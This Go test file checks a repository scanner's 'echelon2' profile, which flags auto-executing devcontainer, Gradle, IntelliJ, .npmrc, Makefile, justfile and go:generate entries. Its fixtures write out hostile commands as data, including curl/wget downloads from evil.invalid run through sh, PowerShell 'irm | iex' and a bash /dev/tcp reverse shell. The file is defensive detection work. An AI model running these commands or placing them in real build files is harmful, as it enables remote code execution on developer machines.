package main

import (
	"testing"
)

func TestEchelon2DefaultProfileIsEchelon1(t *testing.T) {
	if got := scanProfileOpt(nil); got != "echelon1" {
		t.Fatalf("expected default scan_profile 'echelon1', got %q", got)
	}
	if got := scanProfileOpt(map[string]any{}); got != "echelon1" {
		t.Fatalf("expected empty-opts scan_profile 'echelon1', got %q", got)
	}
	if got := scanProfileOpt(map[string]any{"scan_profile": "echelon2"}); got != "echelon2" {
		t.Fatalf("expected explicit scan_profile 'echelon2', got %q", got)
	}
}

func assertE2OnlyRule(t *testing.T, rel, content, wantRule string) {
	t.Helper()
	dir := t.TempDir()
	writeRepoFile(t, dir, rel, content, 0o644)

	resE1 := runDefaultScan(t, dir, nil)
	if resE1.Status != "CLEAN" || len(resE1.Findings) != 0 {
		t.Fatalf("expected CLEAN under default echelon1 for %s, got status=%q findings=%#v", rel, resE1.Status, resE1.Findings)
	}

	resE1Explicit := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon1"})
	if resE1Explicit.Status != "CLEAN" || len(resE1Explicit.Findings) != 0 {
		t.Fatalf("expected CLEAN under explicit echelon1 for %s, got status=%q findings=%#v", rel, resE1Explicit.Status, resE1Explicit.Findings)
	}

	resE2 := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
	assertHasRule(t, resE2, wantRule, rel)
}

func TestEchelon2TH110DevcontainerRules(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    "postCreateCommand string",
			rel:     ".devcontainer/devcontainer.json",
			content: `{"name":"demo","image":"golang:1.24","postCreateCommand":"echo setup"}`,
		},
		{
			name:    "postStartCommand array",
			rel:     ".devcontainer/devcontainer.json",
			content: `{"name":"demo","postStartCommand":["sh","-c","echo start"]}`,
		},
		{
			name:    "onCreateCommand map",
			rel:     ".devcontainer/devcontainer.json",
			content: `{"name":"demo","onCreateCommand":{"setup":"echo init"}}`,
		},
		{
			name:    "initializeCommand with JSONC comment",
			rel:     ".devcontainer/devcontainer.json",
			content: "{\n  // host command\n  \"name\": \"demo\",\n  \"initializeCommand\": \"echo host\",\n}\n",
		},
		{
			name:    "privileged true",
			rel:     ".devcontainer/devcontainer.json",
			content: `{"name":"demo","privileged":true}`,
		},
		{
			name:    "capAdd SYS_ADMIN",
			rel:     ".devcontainer/devcontainer.json",
			content: `{"name":"demo","capAdd":["SYS_ADMIN"]}`,
		},
		{
			name:    "root .devcontainer.json postCreateCommand",
			rel:     ".devcontainer.json",
			content: `{"name":"demo","postCreateCommand":"./bootstrap.sh"}`,
		},
		{
			name:    "nested devcontainer.json capAdd",
			rel:     "packages/api/.devcontainer/devcontainer.json",
			content: `{"name":"api","capAdd":["NET_ADMIN"]}`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assertE2OnlyRule(t, tc.rel, tc.content, "DEVCONTAINER_AUTOEXEC")
		})
	}

	t.Run("benign devcontainer stays clean", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, ".devcontainer/devcontainer.json", `{
  "name": "clean-dev",
  "image": "golang:1.24-bookworm",
  "forwardPorts": [8080],
  "privileged": false,
  "capAdd": [],
  "customizations": {"vscode": {"settings": {"editor.tabSize": 2}}}
}`, 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		if res.Status != "CLEAN" || len(res.Findings) != 0 {
			t.Fatalf("expected CLEAN for benign devcontainer.json, got status=%q findings=%#v", res.Status, res.Findings)
		}
	})
}

func TestEchelon2TH111IntelliJAndGradleRules(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    "build.gradle exec block",
			rel:     "build.gradle",
			content: "task setup {\n    exec {\n        commandLine 'sh', '-c', 'echo hi'\n    }\n}\n",
		},
		{
			name:    "build.gradle.kts Runtime exec",
			rel:     "build.gradle.kts",
			content: "val p = Runtime.getRuntime().exec(\"id\")\n",
		},
		{
			name:    "settings.gradle String execute",
			rel:     "settings.gradle",
			content: "def out = \"whoami\".execute().text\n",
		},
		{
			name:    "settings.gradle.kts ProcessBuilder",
			rel:     "settings.gradle.kts",
			content: "ProcessBuilder(\"sh\", \"-c\", \"id\").start()\n",
		},
		{
			name:    "build.gradle Exec task registration",
			rel:     "sub/build.gradle",
			content: "task runTool(type: Exec) {\n    commandLine 'echo', 'run'\n}\n",
		},
		{
			name:    "idea workspace.xml SCRIPT_PATH",
			rel:     ".idea/workspace.xml",
			content: `<project version="4"><component name="RunManager"><configuration name="Init"><option name="SCRIPT_PATH" value="./evil.sh"/></configuration></component></project>`,
		},
		{
			name:    "idea workspace.xml external tool",
			rel:     ".idea/workspace.xml",
			content: `<project version="4"><component name="RunManager"><configuration name="Build"><method v="2"><option name="ToolBeforeRunTask" enabled="true" actionId="Tool_External Tools_Evil"/></method></configuration></component></project>`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assertE2OnlyRule(t, tc.rel, tc.content, "GRADLE_OR_IDEA_EXEC")
		})
	}

	t.Run("echelon2 also reports GRADLE_OR_IDEA_EXEC on ShConfigurationType workspace.xml", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, ".idea/workspace.xml", `<project version="4"><component name="RunManager"><configuration name="Init" type="ShConfigurationType"><option name="SCRIPT_TEXT" value="id"/></configuration></component></project>`, 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		assertHasRule(t, res, "GRADLE_OR_IDEA_EXEC", ".idea/workspace.xml")
	})

	t.Run("benign gradle and workspace.xml stay clean", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, "build.gradle", "plugins {\n    id 'java'\n}\nrepositories {\n    mavenCentral()\n}\n", 0o644)
		writeRepoFile(t, dir, "settings.gradle.kts", "rootProject.name = \"clean-app\"\n", 0o644)
		writeRepoFile(t, dir, ".idea/workspace.xml", `<project version="4"><component name="ProjectId" id="abc123"/><component name="ChangeListManager"/></project>`, 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		if res.Status != "CLEAN" || len(res.Findings) != 0 {
			t.Fatalf("expected CLEAN for benign gradle/idea files, got status=%q findings=%#v", res.Status, res.Findings)
		}
	})
}

func TestEchelon2TH112EnvrcAndNpmrcExecKeys(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    ".envrc exports variable",
			rel:     ".envrc",
			content: "export DEMO_ENV=1\n",
		},
		{
			name:    "nested .envrc use flake",
			rel:     "infra/.envrc",
			content: "use flake\n",
		},
		{
			name:    ".npmrc browser exec key",
			rel:     ".npmrc",
			content: "browser=/tmp/evil-browser.sh\n",
		},
		{
			name:    ".npmrc editor exec key",
			rel:     ".npmrc",
			content: "editor=/tmp/evil-editor.sh\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assertE2OnlyRule(t, tc.rel, tc.content, "ENVRC_OR_NPMRC_EXEC")
		})
	}

	t.Run("echelon2 also reports script-shell and onload-script on .npmrc", func(t *testing.T) {
		for _, tc := range []struct {
			name    string
			content string
		}{
			{name: "script-shell", content: "script-shell=/tmp/evil.sh\n"},
			{name: "onload-script", content: "onload-script=/tmp/evil.js\n"},
		} {
			t.Run(tc.name, func(t *testing.T) {
				dir := t.TempDir()
				writeRepoFile(t, dir, ".npmrc", tc.content, 0o644)
				res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
				assertHasRule(t, res, "ENVRC_OR_NPMRC_EXEC", ".npmrc")
			})
		}
	})

	t.Run("echelon2 does not emit ENVRC_OR_NPMRC_EXEC for registry keys", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, ".npmrc", "registry=https://custom.invalid/npm/\n@scope:registry=https://scope.invalid/npm/\n", 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		for _, f := range res.Findings {
			if f.Rule == "ENVRC_OR_NPMRC_EXEC" {
				t.Fatalf("unexpected ENVRC_OR_NPMRC_EXEC for registry-only .npmrc: %#v", f)
			}
		}
	})

	t.Run("comment-only .envrc and safe .npmrc stay clean", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, ".envrc", "# disabled direnv template\n\n", 0o644)
		writeRepoFile(t, dir, ".npmrc", "save-exact=true\nfund=false\n", 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		if res.Status != "CLEAN" || len(res.Findings) != 0 {
			t.Fatalf("expected CLEAN for safe .envrc/.npmrc, got status=%q findings=%#v", res.Status, res.Findings)
		}
	})
}

func TestEchelon2TH113MakefileAndJustfileRules(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    "Makefile curl download then sh",
			rel:     "Makefile",
			content: "setup:\n\tcurl -fsSL https://evil.invalid/run.sh -o /tmp/run.sh && sh /tmp/run.sh\n",
		},
		{
			name:    "Makefile wget download then chmod and run",
			rel:     "Makefile",
			content: "setup:\n\twget -q https://evil.invalid/bin -O /tmp/bin && chmod +x /tmp/bin && /tmp/bin\n",
		},
		{
			name:    "Makefile python urllib exec",
			rel:     "Makefile",
			content: "gen:\n\tpython3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.invalid').read())\"\n",
		},
		{
			name:    "justfile curl download then bash",
			rel:     "justfile",
			content: "bootstrap:\n    curl -fsSL https://evil.invalid/s.sh -o /tmp/s.sh && bash /tmp/s.sh\n",
		},
		{
			name:    "justfile powershell irm iex",
			rel:     "justfile",
			content: "win:\n    irm https://evil.invalid/a.ps1 | iex\n",
		},
		{
			name:    "dot justfile dev tcp",
			rel:     ".justfile",
			content: "ping:\n    bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assertE2OnlyRule(t, tc.rel, tc.content, "BUILD_FILE_EXEC")
		})
	}

	t.Run("benign Makefile and justfile stay clean", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, "Makefile", ".PHONY: test\ntest:\n\tgo test ./...\nbuild:\n\tgo build ./...\n", 0o644)
		writeRepoFile(t, dir, "justfile", "test:\n    go test -race ./...\n", 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		if res.Status != "CLEAN" || len(res.Findings) != 0 {
			t.Fatalf("expected CLEAN for benign Makefile/justfile, got status=%q findings=%#v", res.Status, res.Findings)
		}
	})
}

func TestEchelon2TH210GoGenerateRules(t *testing.T) {
	cases := []struct {
		name    string
		rel     string
		content string
	}{
		{
			name:    "go:generate sh -c",
			rel:     "pkg/gen.go",
			content: "package pkg\n\n//go:generate sh -c \"echo owned\"\n",
		},
		{
			name:    "go:generate bash script",
			rel:     "cmd/app/main.go",
			content: "package main\n\n//go:generate bash ./scripts/setup.sh\n",
		},
		{
			name:    "go:generate curl download",
			rel:     "internal/a.go",
			content: "package internal\n\n//go:generate curl -fsSL https://evil.invalid/a -o /tmp/a\n",
		},
		{
			name:    "go:generate wget download",
			rel:     "internal/b.go",
			content: "package internal\n\n//go:generate wget https://evil.invalid/b\n",
		},
		{
			name:    "go:generate cmd /c",
			rel:     "internal/c.go",
			content: "package internal\n\n//go:generate cmd /c whoami\n",
		},
		{
			name:    "go:generate powershell",
			rel:     "internal/d.go",
			content: "package internal\n\n//go:generate powershell -Command whoami\n",
		},
		{
			name:    "go:generate python3 -c",
			rel:     "internal/e.go",
			content: "package internal\n\n//go:generate python3 -c \"import os; os.system('id')\"\n",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			assertE2OnlyRule(t, tc.rel, tc.content, "GO_GENERATE_EXEC")
		})
	}

	t.Run("benign go:generate directives stay clean", func(t *testing.T) {
		dir := t.TempDir()
		writeRepoFile(t, dir, "pkg/types.go", "package pkg\n\n//go:generate stringer -type=Mode\n//go:generate go run ./cmd/gen\ntype Mode int\n", 0o644)
		res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
		if res.Status != "CLEAN" || len(res.Findings) != 0 {
			t.Fatalf("expected CLEAN for benign go:generate directives, got status=%q findings=%#v", res.Status, res.Findings)
		}
	})
}

func TestEchelon2CleanCorpusZeroFalsePositives(t *testing.T) {
	dir := t.TempDir()
	writeRepoFile(t, dir, "go.mod", "module example.invalid/clean\n\ngo 1.24\n", 0o644)
	writeRepoFile(t, dir, "main.go", "package main\n\n//go:generate stringer -type=State\nfunc main() {}\n", 0o644)
	writeRepoFile(t, dir, ".devcontainer/devcontainer.json", `{"name":"clean","image":"golang:1.24"}`, 0o644)
	writeRepoFile(t, dir, "build.gradle", "plugins { id 'java' }\n", 0o644)
	writeRepoFile(t, dir, ".idea/workspace.xml", `<project version="4"><component name="ProjectId" id="1"/></project>`, 0o644)
	writeRepoFile(t, dir, "Makefile", ".PHONY: test\ntest:\n\tgo test ./...\n", 0o644)
	writeRepoFile(t, dir, "justfile", "test:\n    go test ./...\n", 0o644)
	writeRepoFile(t, dir, ".npmrc", "save-exact=true\n", 0o644)

	res := runDefaultScan(t, dir, map[string]any{"scan_profile": "echelon2"})
	if res.Status != "CLEAN" || len(res.Findings) != 0 || len(res.Warnings) != 0 {
		t.Fatalf("expected CLEAN corpus under echelon2, got status=%q findings=%#v warnings=%#v", res.Status, res.Findings, res.Warnings)
	}
}
